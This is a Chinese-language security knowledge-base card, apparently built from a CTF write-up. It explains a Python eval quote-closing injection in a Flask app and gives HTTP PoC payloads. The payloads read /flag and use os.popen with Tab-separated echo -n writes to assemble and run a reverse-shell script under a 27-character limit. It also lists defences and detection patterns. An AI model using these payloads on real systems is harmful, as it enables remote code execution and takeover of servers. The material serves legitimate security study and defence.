---
id: web-python-eval-type-param-quote-break-chunked-script-rce
title: eval 双参数引号模板拼接：单字符参数补引号闭合，27 字符上限下用 Tab 代空格分段写 shell 脚本
type: scenario
domain: web
path: web/python
technique: python-eval-single-char-quote-param-chunked-script
tags:
- python
- flask
- eval
- code-injection
- rce
- length-limit
- space-bypass
- tab
- chunked-write
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1260
  verified_at: '2026-12-14T16:27:02+08:00'
  notes: 已对照原文核对：双参数引号模板、单字符 type 截断、27 字符上限、Tab 代空格与 echo -n 分段写脚本均与原文 PoC 一致；原文未标注受影响版本。
url: /docs/web/python/web-python-eval-type-param-quote-break-chunked-script-rce/
draft: false
kb_aliases:
- eval 双参数引号闭合
- 单字符 type 参数闭合引号
- eval 长度限制绕过
- 27 字符 eval getshell
- Tab 代替空格绕过
- echo -n 分段写脚本
- set_str eval 注入
---

## 一句话结论

当应用把两个用户参数分别拼进 `eval("%s'%s'" % (type, msg))` 的引号内外（且 type 只取首字符）时，把 type 设为 `'`、msg 设为 `+表达式+'`，整串会变成 `''+表达式+''` 的合法 Python 表达式，表达式求值即执行；在 msg 小于 27 字符、空格与下划线被过滤的条件下，可用 Tab（`%09`）代替空格、`echo -n` 免换行追加写文件，分多次请求写入完整 shell 脚本后 `sh` 执行，最终反弹 shell。

## 原理

- **引号模板拼接**：`retstr = "%s'%s'" % (type, str)` 实际生成 `type + "'" + str + "'"`。type 传单个 `'` 时前半段变成 `''`；msg 首尾补 `+`、末尾再补 `'` 后，整串成为 `''+<可控表达式>+''`。`eval` 按表达式求值，可控片段中的函数调用在求值时产生副作用。
- **单字符截断不构成防护**：`request.form['type'][:1]` 只取第一个字符，而闭合引号恰好只需要一个 `'`；截断限制了长度，却保留了最关键的语法符号。
- **长度上限可被分次请求摊薄**：`len(msg) > 27` 只限制单次提交的 msg；应用已 `import os`，27 字符足够容纳一条 `os.popen("echo\t-n\t<片段>>>a")`，用 `>>` 追加把任意长的脚本拆成多次写入，最后 `sh a` 执行。
- **空格黑名单不完整**：`msg.replace(' ','')` 只删除空格；bash 中 Tab 与空格等价，URL 中编码为 `%09`，经表单解码后进入 Python 字符串仍是合法分隔符。下划线过滤同理可用属性访问/字符串拼接绕过，本链只需 `os.popen`、`echo`、`sh`，不含下划线。
- **`echo -n` 抑制换行**：每次追加不带换行，片段按写入顺序精确拼接，避免换行把脚本命令截断。
- **报错不影响执行**：`os.popen` 返回文件对象，`'' + fileobj + ''` 会抛 `TypeError`（can only concatenate str ... to str），但写文件/起进程的副作用在求值阶段已经发生，响应 500 只是表象。

## 触发条件

- `eval`/`exec` 的待求值字符串由多个用户参数按引号模板拼接，尤其是一个参数落在引号边界上（`eval("%s'%s'" % (a, b))`、`eval(f"'{a}'+{b}")` 一类写法）；
- 某个参数被截断为单字符/少数字符，但仍能提供引号、运算符等语法符号；
- 存在长度或字符黑名单，但过滤不完整（只删空格、下划线，未做语法白名单、未处理 Tab）；
- 目标进程已导入 `os` 等常用模块，payload 可以写得很短。

## 利用步骤

1. 测闭合：type 传 `'`、msg 传 `+1+'`，页面渲染出 1 或返回正常值，说明引号闭合成立。
2. 读文件：`type='&msg=%2bopen('/flag').read()%2b'`，整串为 `''+open('/flag').read()+''`，flag 作为 eval 返回值渲染回页面。
3. 受限 getshell：分多次 POST，每次 msg 为 `+os.popen("echo%09-n%09<脚本片段>>>a")+'`，把反弹 shell 脚本片段依次追加到文件 a（Tab 用 `%09`）。
4. 执行脚本：msg 传 `+os.popen("sh%09a")+'`，服务端执行 `sh a`，获得反弹 shell。
5. 每次请求可能返回 500/TypeError，属正常现象，以副作用（文件内容、shell 连接）为准。

## PoC

```http
POST /message HTTP/1.1
Content-Type: application/x-www-form-urlencoded

type='&msg=%2bopen('/flag').read()%2b'
```

```http
# 分多次追加脚本片段（%09 为 Tab，>> 追加）
type='&msg=%2Bos.popen("echo%09-n%09b>>a")%2B'
# ……依次写入完整反弹 shell 脚本内容
type='&msg=%2Bos.popen("sh%09a")%2B'
```

## 变体与关联

- 单参数 eval 拼接注入的通用形态（`#` 注释截断、返回值差异）见 [[web-python-eval-exec-concat-expression-injection]]；本卡差异在双参数引号边界、单字符截断、27 字符硬上限与 Tab/分段写绕过。
- 字符黑名单下可用 `%c`/`chr`/拼接构造字符串（见 [[web-python-eval-percent-c-char-blacklist-file-read]]）。
- 极短长度限制下的载荷压缩思路可参考 pickle 最小载荷卡 [[web-python-deserialization-pickle-minimal-payload-under-length-limit]]。
- 若过滤了下划线，可改用 `getattr`/字符串拼接构造属性名（见 WAF 绕过类卡）。

## 检测与防御

- 根治：不要把不可信输入交给 `eval`/`exec`；动态行为用「名字 → 函数」白名单字典。
- 输入处理：合并连续空白（含 Tab）后再校验；长度限制只能作为补充，不能作为安全边界；对参数做语法白名单而不是子串黑名单。
- 检测：请求体出现 `%09`/制表符、`os.popen`、`open(`、`>>`、`sh` 等组合；响应出现 eval 相关 `TypeError`/`SyntaxError`；Web 进程派生出 `sh`/`echo` 等异常子进程。
- 权限：Web 进程最小权限运行，flag 等敏感文件不可读。
